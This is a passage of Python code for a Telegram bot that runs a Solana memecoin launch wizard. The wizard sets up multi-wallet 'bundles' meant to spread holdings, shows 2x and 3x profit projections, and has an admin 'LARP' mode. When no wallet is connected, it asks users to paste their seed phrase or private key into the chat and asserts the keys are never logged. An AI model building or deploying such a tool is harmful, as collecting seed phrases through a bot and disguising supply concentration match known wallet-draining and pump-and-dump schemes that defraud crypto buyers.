            "name": cached.get("name") or cached.get("symbol") or "Token",
            "symbol": cached.get("symbol") or "TKN",
            "desc": cached.get("desc") or "",
            "image": cached.get("image") or "",
            "twitter": cached.get("twitter") or "",
            "telegram": cached.get("telegram") or "",
            "website": cached.get("website") or "",
            "instagram": "",
        }
    if not meta:
        try:
            await status.edit_text(
                "Couldn\'t load that coin. Try another or paste a link.",
                parse_mode=ParseMode.HTML,
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔥  Trending", callback_data="menu:trending")],
                    [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")],
                ]),
            )
        except Exception:
            pass
        return
    await state.update_data(
        name=meta["name"],
        symbol=meta["symbol"],
        desc=meta.get("desc") or "",
        image=meta.get("image") or "",
        twitter=meta.get("twitter") or "",
        telegram=meta.get("telegram") or "",
        website=meta.get("website") or "",
        instagram="",
        supply=1_000_000_000,
        from_pump=True,
        socials_done=True,
        bundle=10,
        pump_socials_raw={
            "twitter": meta.get("twitter") or "",
            "telegram": meta.get("telegram") or "",
            "website": meta.get("website") or "",
        },
    )
    try:
        await status.delete()
    except Exception:
        pass
    preview = (
        f"<b>{meta['name']}</b>  ·  ${meta['symbol']}\n\n"
        f"Image attached\n"
        f"X: {meta.get('twitter') or '—'}\n"
        f"TG: {meta.get('telegram') or '—'}\n"
        f"Web: {meta.get('website') or '—'}\n\n"
        f"Confirm this coin?"
    )
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="✅  Confirm", callback_data="pump:confirm")],
        [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")],
    ])
    sent = await safe_edit_message(cb, preview, reply_markup=kb, parse_mode=ParseMode.HTML)
    await _track_bot_msg(state, sent or cb.message)
    await state.set_state(LaunchStates.waiting_pump_confirm)


@router.callback_query(F.data == "pump:confirm")
async def pump_confirm(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    data = await state.get_data()
    # Ask wallet count first
    text = (
        f"<b>{data.get('name','')}</b>  ·  ${data.get('symbol','')}\n\n"
        f"How many wallets for the bundle?\n"
        f"5–25"
    )
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="5", callback_data="pumpw:5"),
         InlineKeyboardButton(text="10", callback_data="pumpw:10"),
         InlineKeyboardButton(text="15", callback_data="pumpw:15")],
        [InlineKeyboardButton(text="20", callback_data="pumpw:20"),
         InlineKeyboardButton(text="25", callback_data="pumpw:25")],
        [InlineKeyboardButton(text="✖️  Cancel", callback_data="menu:main")],
    ])
    sent = await safe_edit_message(cb, text, reply_markup=kb, parse_mode=ParseMode.HTML)
    await _track_bot_msg(state, sent or cb.message)
    await state.set_state(LaunchStates.waiting_bundle)

@router.callback_query(F.data.startswith("pumpw:"))
async def pump_wallet_count(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    n = int(cb.data.split(":")[1])
    await state.update_data(bundle=n)
    # Now ask SOL
    text = (
        f"<b>How much SOL do you want to put in?</b>\n\n"
        f"Recommendations\n"
        f"• 1.5–3 SOL — small test\n"
        f"• 5–10 SOL — standard\n"
        f"• 15+ SOL — heavy\n\n"
        f"Minimum — <b>{MIN_INVEST_SOL} SOL</b>"
    )
    sent = await safe_edit_message(cb, text, reply_markup=invest_kb(back_to="pump"), parse_mode=ParseMode.HTML)
    await _track_bot_msg(state, sent or cb.message)
    await state.set_state(LaunchStates.waiting_invest)

@router.callback_query(F.data == "launch:resume")
async def launch_resume(cb: CallbackQuery, state: FSMContext):
    sess = get_session(cb.from_user.id)
    draft = getattr(sess, "launch_draft", None)
    if not draft or not draft.get("name"):
        await cb.answer("No saved launch", show_alert=True)
        return
    await state.clear()
    await state.update_data(
        name=draft.get("name") or "Token",
        symbol=draft.get("symbol") or "TKN",
        desc=draft.get("desc") or "",
        image=draft.get("image") or "",
        twitter=draft.get("twitter") or "",
        telegram=draft.get("telegram") or "",
        website=draft.get("website") or "",
        instagram=draft.get("instagram") or "",
        supply=draft.get("supply") or 1_000_000_000,
        bundle=int(draft.get("bundle") or 10),
        invest=float(draft.get("invest") or MIN_INVEST_SOL),
        from_pump=bool(draft.get("from_pump")),
        socials_done=True,
    )
    sess.launch_draft = None
    try:
        _save_state()
    except Exception:
        pass
    await cb.answer("Resuming")
    await _show_launch_preview(cb, state, float(draft.get("invest") or MIN_INVEST_SOL), sess)


# legacy socials yes/no kept for old messages
@router.callback_query(F.data.in_({"pump:socials:yes", "pump:socials:no"}), LaunchStates.waiting_pump_socials)
async def launch_pump_socials(cb: CallbackQuery, state: FSMContext):
    data = await state.get_data()
    if cb.data.endswith(":no"):
        await state.update_data(twitter="", telegram="", website="", instagram="")
    else:
        raw = data.get("pump_socials_raw") or {}
        await state.update_data(
            twitter=raw.get("twitter") or "",
            telegram=raw.get("telegram") or "",
            website=raw.get("website") or "",
            instagram="",
        )
    await state.update_data(from_pump=True, socials_done=True)
    data = await state.get_data()
    text = (
        f"✅ <b>Token locked</b> — ${data.get('symbol', '')} · {data.get('name', '')}\n\n"
        "<b>How much SOL do you want to put in?</b>\n\n"
        f"Minimum — <b>{MIN_INVEST_SOL} SOL</b>"
    )
    await safe_edit_message(cb, text, reply_markup=invest_kb(back_to="pump"), parse_mode=ParseMode.HTML)
    await state.set_state(LaunchStates.waiting_invest)
    await cb.answer()


@router.message(LaunchStates.waiting_name, ~F.text.startswith("/"))
async def launch_name(message: Message, state: FSMContext):
    name = (message.text or "").strip()[:50]
    if not name:
        await message.answer("<b>Name required</b>\n\n<i>1–50 characters.</i>", reply_markup=launch_nav_kb(), parse_mode=ParseMode.HTML)
        return
    data = await state.get_data()
    patch = {"name": name, "supply": 1_000_000_000}
    if "twitter" not in data:
        patch.update(twitter="", telegram="", instagram="", website="")
    await state.update_data(**patch)
    data = await state.get_data()
    # Editing from confirm → jump back to review
    if data.get("invest"):
        sess = get_session(message.from_user.id)
        await _show_launch_preview(message, state, float(data["invest"]), sess)
        return
    await message.answer(
        _launch_progress("symbol")
        + f"Name set — <b>{name}</b>\n\n"
        "<b>Ticker</b>\n"
        "<i>2–25 letters, A–Z</i>\n"
        "Example: <code>PEPE</code>",
        reply_markup=launch_nav_kb(back_to="name"),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_symbol)


@router.message(LaunchStates.waiting_symbol, ~F.text.startswith("/"))
async def launch_symbol(message: Message, state: FSMContext):
    sym = (message.text or "").strip().upper().replace("$", "")[:25]
    if len(sym) < 2 or not sym.isalpha():
        await message.answer("<b>Invalid ticker</b>\n\n<i>Must be 2–25 letters (A–Z).</i>", reply_markup=launch_nav_kb(back_to="name"), parse_mode=ParseMode.HTML)
        return
    await state.update_data(symbol=sym)
    data = await state.get_data()
    if data.get("invest"):
        sess = get_session(message.from_user.id)
        await _show_launch_preview(message, state, float(data["invest"]), sess)
        return
    await message.answer(
        _launch_progress("desc")
        + f"<b>${sym}</b> · {data.get('name', '')}\n\n"
        "<b>Description</b>\n"
        "<i>Optional · 1–2 lines · no links</i>",
        reply_markup=launch_nav_kb(back_to="symbol", skip=True),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_desc)


@router.message(LaunchStates.waiting_desc, ~F.text.startswith("/"))
async def launch_desc(message: Message, state: FSMContext):
    desc = (message.text or "").strip()
    if desc.lower() == "skip":
        desc = ""
    await state.update_data(desc=desc[:500])
    data = await state.get_data()
    if data.get("invest"):
        sess = get_session(message.from_user.id)
        await _show_launch_preview(message, state, float(data["invest"]), sess)
        return
    await message.answer(
        _launch_progress("image")
        + f"<b>${data.get('symbol', '')}</b> · desc {'set' if desc else 'skipped'}\n\n"
        "<b>Token image</b>\n"
        "<i>PNG/JPG · square · ≥512px\n"
        "Send a photo, a URL, or skip.</i>",
        reply_markup=launch_nav_kb(back_to="desc", skip=True),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_image)


@router.message(LaunchStates.waiting_image, ~F.text.startswith("/"))
async def launch_image(message: Message, state: FSMContext):
    img = ""
    if message.photo:
        img = message.photo[-1].file_id
    else:
        text = (message.text or "").strip()
        if text.lower() == "skip":
            img = ""
        elif text.startswith("http://") or text.startswith("https://"):
            img = text[:300]
        else:
            await message.answer(
                "<b>Image required</b>\n\n"
                "Send a <b>photo</b>, an image <b>URL</b>, or tap <b>Skip</b>.",
                reply_markup=launch_nav_kb(back_to="desc", skip=True),
                parse_mode=ParseMode.HTML,
            )
            return
    await state.update_data(image=img)
    data = await state.get_data()
    if data.get("invest"):
        sess = get_session(message.from_user.id)
        await _show_launch_preview(message, state, float(data["invest"]), sess)
        return
    note = "Image attached" if img else "Image skipped"
    await message.answer(
        _launch_progress("bundle")
        + f"{note}\n"
        f"${data.get('symbol', '')} · {data.get('name', '')}\n\n"
        "<b>Bundle size</b>\n"
        "<i>More wallets = wider spread</i>",
        reply_markup=bundle_kb(),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_bundle)


@router.callback_query(F.data.startswith("bundle:"), LaunchStates.waiting_bundle)
async def launch_bundle_btn(cb: CallbackQuery, state: FSMContext):
    part = cb.data.split(":")[1]
    if part == "custom":
        data = await state.get_data()
        back = "pump" if data.get("from_pump") else "image"
        await safe_edit_message(
            cb,
            _launch_progress("bundle")
            + "<b>Custom bundle size</b>\n\n"
            "Send a number <b>1–25</b>:",
            reply_markup=launch_nav_kb(back_to=back),
            parse_mode=ParseMode.HTML,
        )
        await cb.answer()
        return
    try:
        bundle = max(1, min(25, int(part)))
    except Exception:
        bundle = 10
    await state.update_data(bundle=bundle)
    data = await state.get_data()
    if data.get("invest"):
        sess = get_session(cb.from_user.id)
        await cb.answer()
        await _show_launch_preview(cb, state, float(data["invest"]), sess)
        return
    if data.get("from_pump") or data.get("socials_done"):
        sess = get_session(cb.from_user.id)
        bal = sess.wallets[sess.active_wallet_idx].balance_sol if sess.wallets else 0.0
        await safe_edit_message(
            cb,
            _launch_progress("invest")
            + f"${data.get('symbol', '')} · bundle ×{bundle}\n\n"
            "<b>Dev buy</b>\n"
            f"Balance — <b>{bal:.4f} SOL</b>\n"
            f"Minimum — <b>{MIN_INVEST_SOL} SOL</b>\n\n"
            "<i>How much SOL for this bundle?</i>",
            reply_markup=invest_kb(back_to="bundle"),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_invest)
        await cb.answer()
        return
    await safe_edit_message(
        cb,
        _launch_progress("socials")
        + f"Bundle ×<b>{bundle}</b> · ${data.get('symbol', '')}\n\n"
        "<b>Socials</b> <i>(optional)</i>\n"
        "Pick a platform or skip.",
        reply_markup=socials_kb(),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_socials)
    await cb.answer()


@router.message(LaunchStates.waiting_bundle)
async def launch_bundle_custom_msg(message: Message, state: FSMContext):
    try:
        bundle = max(1, min(25, int((message.text or "").strip())))
    except ValueError:
        data = await state.get_data()
        back = "pump" if data.get("from_pump") else "image"
        await message.answer("Send a number 1–25.", reply_markup=launch_nav_kb(back_to=back))
        return
    await state.update_data(bundle=bundle)
    data = await state.get_data()
    if data.get("from_pump") or data.get("socials_done"):
        sess = get_session(message.from_user.id)
        bal = sess.wallets[sess.active_wallet_idx].balance_sol if sess.wallets else 0.0
        await message.answer(
            _launch_progress("invest")
            + f"${data.get('symbol', '')} · bundle ×{bundle}\n\n"
            "<b>Dev buy</b>\n"
            f"Balance — <b>{bal:.4f} SOL</b>\n"
            f"Minimum — <b>{MIN_INVEST_SOL} SOL</b>\n\n"
            "<i>How much SOL for this bundle?</i>",
            reply_markup=invest_kb(back_to="bundle"),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_invest)
        return
    await message.answer(
        _launch_progress("socials")
        + f"Bundle ×<b>{bundle}</b> · ${data.get('symbol', '')}\n\n"
        "<b>Socials</b> <i>(optional)</i>\n"
        "Pick a platform or skip.",
        reply_markup=socials_kb(),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_socials)


@router.callback_query(F.data.startswith("social:"), LaunchStates.waiting_socials)
async def social_pick(cb: CallbackQuery, state: FSMContext):
    platform = cb.data.split(":")[1]
    labels = {"x": "X / Twitter URL", "tg": "Telegram URL", "web": "Website URL", "ig": "Instagram URL"}
    await state.update_data(_social_pending=platform)
    await safe_edit_message(
        cb,
        _launch_progress("socials")
        + f"<b>{labels.get(platform, 'URL')}</b>\n\n"
        "Send the full URL:",
        reply_markup=launch_nav_kb(back_to="bundle"),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_social_link)
    await cb.answer()


@router.message(LaunchStates.waiting_social_link)
async def social_link_receive(message: Message, state: FSMContext):
    data = await state.get_data()
    platform = data.get("_social_pending", "x")
    url = (message.text or "").strip()[:120]
    key = {"x": "twitter", "tg": "telegram", "web": "website", "ig": "instagram"}.get(platform, "twitter")
    await state.update_data(**{key: url, "_social_pending": None})
    data = await state.get_data()
    filled = [k for k in ("twitter", "telegram", "website", "instagram") if data.get(k)]
    await message.answer(
        _launch_progress("socials")
        + f"Saved <b>{key}</b>.\n"
        + (f"Linked: {', '.join(filled)}\n\n" if filled else "\n")
        + "Add another, or press <b>Done</b> / <b>Skip</b>.",
        reply_markup=socials_kb(),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_socials)


@router.callback_query(F.data.in_({"socials:skip", "socials:done"}), LaunchStates.waiting_socials)
async def socials_done(cb: CallbackQuery, state: FSMContext):
    sess = get_session(cb.from_user.id)
    bal = sess.wallets[sess.active_wallet_idx].balance_sol if sess.wallets else 0.0
    data = await state.get_data()
    await safe_edit_message(
        cb,
        _launch_progress("invest")
        + f"${data.get('symbol', '')} · bundle ×{data.get('bundle', 10)}\n\n"
        "<b>Dev buy</b>\n"
        f"Balance — <b>{bal:.4f} SOL</b>\n"
        f"Minimum — <b>{MIN_INVEST_SOL} SOL</b>\n\n"
        "<i>How much SOL for this bundle?</i>",
        reply_markup=invest_kb(),
        parse_mode=ParseMode.HTML,
    )
    await state.set_state(LaunchStates.waiting_invest)
    await cb.answer()


@router.callback_query(F.data.startswith("invest:"), LaunchStates.waiting_invest)
async def launch_invest_btn(cb: CallbackQuery, state: FSMContext):
    part = cb.data.split(":")[1]
    if part == "custom":
        await safe_edit_message(
            cb,
            _launch_progress("invest")
            + "<b>Custom amount</b>\n\n"
            f"Send invest amount in SOL (minimum <b>{MIN_INVEST_SOL}</b>):",
            reply_markup=launch_nav_kb(back_to="socials"),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_invest_custom)
        await cb.answer()
        return
    try:
        invest = float(part)
    except ValueError:
        await cb.answer("Invalid amount", show_alert=True)
        return
    await _finish_invest_choice(cb, state, invest)


@router.callback_query(F.data == "launch:skip")
async def launch_skip(cb: CallbackQuery, state: FSMContext):
    """Skip optional fields (desc / image) depending on current state."""
    cur = await state.get_state()
    if cur == LaunchStates.waiting_desc.state:
        await state.update_data(desc="")
        data = await state.get_data()
        await safe_edit_message(
            cb,
            _launch_progress("image")
            + f"✅ ${data.get('symbol', '')}  ·  desc skipped\n\n"
            "🖼 <b>Token image</b>\nSend photo, URL, or Skip.",
            reply_markup=launch_nav_kb(back_to="desc", skip=True),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_image)
    elif cur == LaunchStates.waiting_image.state:
        await state.update_data(image="")
        data = await state.get_data()
        await safe_edit_message(
            cb,
            _launch_progress("bundle")
            + f"⏭ Image skipped\n${data.get('symbol', '')} · {data.get('name', '')}\n\n"
            "👥 <b>Bundle size</b>:",
            reply_markup=bundle_kb(),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_bundle)
    else:
        await cb.answer("Nothing to skip here", show_alert=False)
        return
    await cb.answer()


@router.callback_query(F.data.startswith("launch:back:"))
async def launch_back(cb: CallbackQuery, state: FSMContext):
    target = cb.data.split(":")[-1]
    data = await state.get_data()
    if target == "pump":
        # Back to invest step for imported tokens (skip socials yes/no)
        text_msg = (
            f"✅ <b>Token locked</b> — ${data.get('symbol', '')} · {data.get('name', '')}\n\n"
            "<b>How much SOL do you want to put in?</b>\n\n"
            f"Minimum — <b>{MIN_INVEST_SOL} SOL</b>"
        )
        await safe_edit_message(cb, text_msg, reply_markup=invest_kb(back_to="pump"), parse_mode=ParseMode.HTML)
        await state.set_state(LaunchStates.waiting_invest)
        await cb.answer()
        return

    elif target == "symbol":
        await safe_edit_message(
            cb,
            _launch_progress("symbol")
            + f"Name: <b>{data.get('name', '')}</b>\n\n"
            "<b>Ticker</b>\n"
            "<i>2–25 letters, A–Z</i>",
            reply_markup=launch_nav_kb(back_to="name"),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_symbol)
    elif target == "desc":
        await safe_edit_message(
            cb,
            _launch_progress("desc")
            + f"<b>${data.get('symbol', '')}</b> · {data.get('name', '')}\n\n"
            "<b>Description</b>\n"
            "<i>Optional · 1–2 lines</i>",
            reply_markup=launch_nav_kb(back_to="symbol", skip=True),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_desc)
    elif target == "image":
        await safe_edit_message(
            cb,
            _launch_progress("image")
            + f"<b>${data.get('symbol', '')}</b>\n\n"
            "<b>Token image</b>\n"
            "Send a photo, URL, or skip.",
            reply_markup=launch_nav_kb(back_to="desc", skip=True),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_image)
    elif target == "bundle":
        back = "pump" if data.get("from_pump") else "image"
        await safe_edit_message(
            cb,
            _launch_progress("bundle")
            + f"${data.get('symbol', '')} · {data.get('name', '')}\n\n"
            "<b>Bundle size</b>\n"
            "<i>More wallets = wider spread</i>",
            reply_markup=bundle_kb(back_to=back),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_bundle)
    elif target == "socials":
        # Manual path only
        if data.get("from_pump") or data.get("socials_done"):
            back = "pump" if data.get("from_pump") else "image"
            await safe_edit_message(
                cb,
                _launch_progress("bundle")
                + f"${data.get('symbol', '')} · {data.get('name', '')}\n\n"
                "<b>Bundle size</b>",
                reply_markup=bundle_kb(back_to=back),
                parse_mode=ParseMode.HTML,
            )
            await state.set_state(LaunchStates.waiting_bundle)
        else:
            await safe_edit_message(
                cb,
                _launch_progress("socials")
                + f"Bundle ×<b>{data.get('bundle', 10)}</b> · ${data.get('symbol', '')}\n\n"
                "<b>Socials</b> <i>(optional)</i>\n"
                "Pick a platform or skip.",
                reply_markup=socials_kb(),
                parse_mode=ParseMode.HTML,
            )
            await state.set_state(LaunchStates.waiting_socials)
    else:
        await cb.answer("Back")
        return
    await cb.answer()


@router.message(LaunchStates.waiting_invest_custom, ~F.text.startswith("/"))
async def launch_invest_custom(message: Message, state: FSMContext):
    try:
        invest = float((message.text or "").strip().replace(",", ""))
    except ValueError:
        await message.answer(
            "<b>Invalid number</b>\n\n"
            "Send e.g. <code>7.5</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    if invest < MIN_INVEST_SOL:
        await message.answer(
            f"<b>Minimum invest is {MIN_INVEST_SOL} SOL</b>\n\n"
            "<i>Send a higher amount or cancel.</i>",
            parse_mode=ParseMode.HTML,
        )
        return
    sess = get_session(message.from_user.id)
    bal = sess.wallets[sess.active_wallet_idx].balance_sol if sess.wallets else 0.0
    if invest > bal + 1e-9:
        await message.answer(
            "<b>Insufficient balance</b>\n"
            "────────────────────\n\n"
            f"Invest — <b>{invest:.4f} SOL</b>\n"
            f"Available — <b>{bal:.4f} SOL</b>",
            parse_mode=ParseMode.HTML,
            reply_markup=invest_kb(),
        )
        await state.set_state(LaunchStates.waiting_invest)
        return
    await state.update_data(invest=invest)
    await _show_launch_preview(message, state, invest, sess)


async def _finish_invest_choice(cb: CallbackQuery, state: FSMContext, invest: float):
    if invest < MIN_INVEST_SOL:
        await cb.answer(f"Minimum is {MIN_INVEST_SOL} SOL", show_alert=True)
        return
    sess = get_session(cb.from_user.id)
    data = await state.get_data()
    if not data.get("bundle"):
        await state.update_data(bundle=10)
    # No wallet yet — amount still OK; confirm step asks to connect
    if sess.wallets:
        bal = sess.wallets[sess.active_wallet_idx].balance_sol
        if invest > bal + 1e-9:
            await cb.answer()
            back = "pump" if data.get("from_pump") else "socials"
            await safe_edit_message(cb,
                "<b>Insufficient balance</b>\n"
                "────────────────────\n\n"
                f"Invest — <b>{invest:.4f} SOL</b>\n"
                f"Available — <b>{bal:.4f} SOL</b>",
                reply_markup=invest_kb(back_to=back),
                parse_mode=ParseMode.HTML,
            )
            return
    await state.update_data(invest=invest)
    await cb.answer()
    await _show_launch_preview(cb, state, invest, sess)


async def _show_launch_preview(src, state: FSMContext, invest: float, sess: UserSession):
    data = await state.get_data()
    bundle = data.get("bundle", 10)
    socials_line = []
    if data.get("twitter"): socials_line.append(f"X: {data['twitter']}")
    if data.get("telegram"): socials_line.append(f"TG: {data['telegram']}")
    if data.get("instagram"): socials_line.append(f"IG: {data['instagram']}")
    if data.get("website"): socials_line.append(f"Web: {data['website']}")
    socials_txt = ", ".join(socials_line) if socials_line else "—"
    img = data.get("image") or ""

    summary = (
        _launch_progress("confirm")
        + "<b>Review</b>\n\n"
        f"<b>Name</b> — {data.get('name', '')}\n"
        f"<b>Ticker</b> — ${data.get('symbol', '')}\n"
        f"<b>Bundle</b> — ×{bundle}\n"
        f"<b>Invest</b> — {invest:.4f} SOL\n"
        f"<b>Description</b> — {data.get('desc') or '—'}\n"
        f"<b>Socials</b> — {socials_txt}\n"
        f"<b>Image</b> — {'attached' if img else '—'}\n\n"
        f"<b>If 2x</b> — ~{invest * 2:.2f} SOL\n"
        f"<b>If 3x</b> — ~{invest * 3:.2f} SOL\n\n"
        "<i>Edit a field below, or confirm to deploy.</i>"
    )
    kb = confirm_kb(from_pump=bool(data.get("from_pump")))

    async def _send(target):
        sent = None
        # Prefer photo+caption when image is a Telegram file_id or http(s) URL
        if img and not img.startswith("http"):
            try:
                sent = await target.answer_photo(photo=img, caption=summary, reply_markup=kb, parse_mode=ParseMode.HTML)
            except Exception as e:
                log.warning("confirm photo file_id failed: %s", e)
        if sent is None and img and img.startswith("http"):
            try:
                sent = await target.answer_photo(photo=img, caption=summary, reply_markup=kb, parse_mode=ParseMode.HTML)
            except Exception as e:
                log.warning("confirm photo url failed: %s", e)
        if sent is None:
            sent = await target.answer(summary, reply_markup=kb, parse_mode=ParseMode.HTML)
        await _track_bot_msg(state, sent)

    if hasattr(src, "message") and hasattr(src, "answer"):
        # CallbackQuery
        try:
            await _send(src.message)
        except Exception:
            try:
                await src.message.edit_text(summary, reply_markup=kb, parse_mode=ParseMode.HTML)
            except Exception:
                await src.message.answer(summary, reply_markup=kb, parse_mode=ParseMode.HTML)
    else:
        await _send(src)
    await state.set_state(LaunchStates.confirm)


@router.callback_query(F.data.startswith("launch:edit:"), LaunchStates.confirm)
async def launch_edit_field(cb: CallbackQuery, state: FSMContext):
    field = cb.data.split(":")[-1]
    data = await state.get_data()
    await cb.answer()
    if field == "name":
        await safe_edit_message(
            cb,
            _launch_progress("name")
            + f"Current: <b>{data.get('name', '')}</b>\n\n"
            "✏️ Send a new <b>name</b> (1–50 chars):",
            reply_markup=launch_nav_kb(back_to="confirm"),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_name)
    elif field == "symbol":
        await safe_edit_message(
            cb,
            _launch_progress("symbol")
            + f"Current: <b>${data.get('symbol', '')}</b>\n\n"
            "🔤 Send a new <b>ticker</b> (2–25 letters):",
            reply_markup=launch_nav_kb(back_to="confirm"),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_symbol)
    elif field == "desc":
        await safe_edit_message(
            cb,
            _launch_progress("desc")
            + f"Current: {data.get('desc') or '—'}\n\n"
            "📝 Send a new <b>description</b> or Skip:",
            reply_markup=launch_nav_kb(back_to="confirm", skip=True),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_desc)
    elif field == "image":
        await safe_edit_message(
            cb,
            _launch_progress("image")
            + "🖼 Send a new <b>photo</b>, URL, or Skip:",
            reply_markup=launch_nav_kb(back_to="confirm", skip=True),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_image)
    elif field == "bundle":
        await safe_edit_message(
            cb,
            _launch_progress("bundle")
            + f"Current bundle: <b>×{data.get('bundle', 10)}</b>\n\n"
            "👥 Choose a new size:",
            reply_markup=bundle_kb(),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_bundle)
    elif field == "invest":
        sess = get_session(cb.from_user.id)
        bal = sess.wallets[sess.active_wallet_idx].balance_sol if sess.wallets else 0.0
        await safe_edit_message(
            cb,
            _launch_progress("invest")
            + f"Current: <b>{data.get('invest', 0)} SOL</b> · bal {bal:.4f}\n\n"
            "Choose a new size:",
            reply_markup=invest_kb(),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_invest)
    elif field == "socials":
        await safe_edit_message(
            cb,
            _launch_progress("socials")
            + "🔗 Edit socials — pick a platform or Done:",
            reply_markup=socials_kb(),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_socials)


@router.callback_query(F.data == "launch:confirm", LaunchStates.confirm)
async def launch_confirm(cb: CallbackQuery, state: FSMContext):
    uid = cb.from_user.id
    if not _rate_ok(uid, "launch"):
        await cb.answer("Too many launches — wait a bit", show_alert=True)
        return
    # Clear leftover wizard screens before deploy spam
    try:
        await _purge_bot_msgs(cb.bot, cb.message.chat.id, state, keep=None)
    except Exception:
        pass

    sess = get_session(uid)
    data = await state.get_data()
    invest = float(data.get("invest") or 0)
    if invest < MIN_INVEST_SOL:
        await cb.answer("Invest amount missing or below min SOL", show_alert=True)
        return
    # Apply promo SOL credit if any (shown only at confirm)
    credit_used = 0.0
    if getattr(sess, "sol_credit", 0) > 0:
        credit_used = min(sess.sol_credit, invest)
        sess.sol_credit = round(sess.sol_credit - credit_used, 4)
        invest = round(invest - credit_used, 4)
        await cb.message.answer(
            f"<b>Fuel credit applied</b> — -{credit_used:.2f} SOL\n"
            f"Remaining credit — <b>{sess.sol_credit:.2f} SOL</b>",
            parse_mode=ParseMode.HTML,
        )


    if not sess.wallets:
        await cb.answer()
        # Keep a resume draft so connect → continue doesn't lose the launch
        sess.launch_draft = {
            "name": data.get("name"),
            "symbol": data.get("symbol"),
            "desc": data.get("desc"),
            "image": data.get("image"),
            "twitter": data.get("twitter"),
            "telegram": data.get("telegram"),
            "website": data.get("website"),
            "instagram": data.get("instagram"),
            "bundle": data.get("bundle") or 10,
            "invest": invest,
            "from_pump": bool(data.get("from_pump")),
            "supply": data.get("supply") or 1_000_000_000,
        }
        try:
            _save_state()
        except Exception:
            pass
        await safe_edit_message(cb,
            "<b>Almost there</b>\n"
            "────────────────────\n\n"
            "Connect a wallet to finish this launch.\n\n"
            "Tap below, paste your phrase or private key.\n"
            "Your token setup is saved — you won\'t redo it.\n\n"
            "<i>Keys stay in memory only — never logged.</i>",
            reply_markup=wallets_empty_kb(),
            parse_mode=ParseMode.HTML,
        )
        await state.clear()
        return

    active = sess.wallets[sess.active_wallet_idx]
    if active.balance_sol < MIN_INVEST_SOL:
        await cb.answer()
        await safe_edit_message(cb,
            "<b>Insufficient balance</b>\n"
            "────────────────────\n\n"
            f"Available — <b>{active.balance_sol:.4f} SOL</b>\n"
            f"Minimum required — <b>{MIN_INVEST_SOL} SOL</b>\n\n"
            "<i>Fund this wallet and try again. Empty or under-funded wallets cannot launch.</i>",
            reply_markup=wallets_kb(True),
            parse_mode=ParseMode.HTML,
        )
        await state.clear()
        return
    if invest > active.balance_sol + 1e-9:
        await cb.answer()
        await safe_edit_message(cb, 
            "<b>Insufficient balance</b>\n"
            "────────────────────\n\n"
            f"Invest — <b>{invest:.4f} SOL</b>\n"
            f"Available — <b>{active.balance_sol:.4f} SOL</b>",
            reply_markup=invest_kb(),
            parse_mode=ParseMode.HTML,
        )
        await state.set_state(LaunchStates.waiting_invest)
        return

    if sess.launches_left <= 0 and not (LARP_ENABLED and uid in ADMIN_IDS):
        await cb.answer()
        invoice_id = random.randint(1, 99999)
        amount_display = f"{int(LAUNCH_FEE_SOL)}.{invoice_id:09d}"[:12]
        pay_to = PAYMENT_RECEIVER
        if not pay_to or len(pay_to) < 32:
            pay_to = "4tVAsePqeGWgcqiPRL9ByFXiaHqhukYesva7y5r1jxxY"
        expires = time.strftime("%b %d, %H:%M UTC", time.gmtime(time.time() + 86400))
        sess.pending_invoice = {
            "id": invoice_id,
            "amount": LAUNCH_FEE_SOL + (invoice_id / 1e9),
            "amount_display": amount_display,
            "pay_to": pay_to,
            "created": time.time(),
            "expires": time.time() + 86400,
            "grants": LAUNCHES_PER_CYCLE,
        }
        text = (
            "<b>Cycle complete</b>\n\n"
            f"You've used your {LAUNCHES_PER_CYCLE}-launch cycle.\n\n"
            f"Due  <code>{amount_display} SOL</code>\n"
            f"Unlocks  +{LAUNCHES_PER_CYCLE} launches\n"
            f"Expires  {expires}\n\n"
            "<b>Send to</b>\n"
            f"<code>{pay_to}</code>\n\n"
            "<i>Send the exact amount shown — last digits are your invoice ID.\n"
            "Launches unlock automatically after payment confirms.</i>"
        )
        kb = InlineKeyboardBuilder()
        kb.row(InlineKeyboardButton(text="I've paid — check now", callback_data="promo:checkpay"))
        kb.row(InlineKeyboardButton(text="Redeem promo code", callback_data="promo:enter"))
        kb.row(InlineKeyboardButton(text="← Back", callback_data="menu:main"))
